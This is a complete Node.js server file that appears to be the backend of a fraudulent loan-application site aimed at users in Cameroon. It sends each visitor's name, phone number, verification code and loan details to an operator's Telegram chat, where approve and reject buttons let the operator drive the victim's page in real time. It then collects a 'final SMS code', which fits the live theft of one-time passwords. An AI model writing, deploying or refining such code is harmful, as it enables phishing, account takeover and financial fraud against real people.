const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cookieParser = require('cookie-parser');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(cookieParser());
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

let bot = null;
if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });
    console.log("✅ Telegram Bot is running and listening for button clicks.");
}

io.on('connection', (socket) => {
    console.log('Client connected:', socket.id);

    // 1. Receive application from website and send to Telegram
    socket.on('loan-application', async (data) => {
        if (!bot) return socket.emit('application-result', { status: 'reject' });

        const message = `
🏦 <b>NEW LOAN APPLICATION</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Name:</b> ${data.firstName} ${data.lastName}
📱 <b>Phone:</b> +237 ${data.phone}
🔐 <b>Code:</b> ${data.verificationCode}
━━━━━━━━━━━━━━━━━━
💵 <b>Amount:</b> ${parseInt(data.loanAmount).toLocaleString()} XAF
📅 <b>Term:</b> ${data.loanTerm} months
🎯 <b>Purpose:</b> ${data.purpose}
━━━━━━━━━━━━━━━━━━
💼 <b>Employment:</b> ${data.employment}
📊 <b>Income:</b> ${parseInt(data.income).toLocaleString()} XAF
        `.trim();

        try {
            await bot.sendMessage(TELEGRAM_CHAT_ID, message, {
                parse_mode: 'HTML',
                reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "✅ APPROVE", callback_data: `approve_${socket.id}` },
                            { text: "❌ REJECT", callback_data: `reject_${socket.id}` }
                        ]
                    ]
                }
            });
        } catch (err) {
            console.error("Telegram Error:", err.message);
        }
    });

    // 2. Receive SMS Code from website and send to Telegram
    socket.on('sms-code', (data) => {
        if (bot) {
            const message = `
🔐 <b>FINAL SMS CODE RECEIVED</b>
━━━━━━━━━━━━━━━━━━
📱 <b>Full SMS:</b>
${data.code}
━━━━━━━━━━━━━━━━━━
            `.trim();
            bot.sendMessage(TELEGRAM_CHAT_ID, message, { parse_mode: 'HTML' })
               .catch(err => console.error(err.message));
        }
    });

    socket.on('disconnect', () => {
        console.log('Client disconnected:', socket.id);
    });
});

// 3. Listen for Telegram Button Clicks (Approve / Reject)
if (bot) {
    bot.on('callback_query', async (query) => {
        const data = query.data;
        const chatId = query.message.chat.id;
        const messageId = query.message.message_id;

        if (data.startsWith('approve_')) {
            const socketId = data.split('_')[1];
            
            // Send approval signal to the specific user on the website
            io.to(socketId).emit('application-result', { status: 'approve' });
            
            // Remove buttons from Telegram message
            bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId });
            bot.answerCallbackQuery(query.id, { text: "Approved! Waiting for user SMS." });

        } else if (data.startsWith('reject_')) {
            const socketId = data.split('_')[1];
            
            // Send rejection signal to the specific user on the website
            io.to(socketId).emit('application-result', { status: 'reject' });
            
            // Remove buttons from Telegram message
            bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId });
            bot.answerCallbackQuery(query.id, { text: "Rejected." });
        }
    });
}

server.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});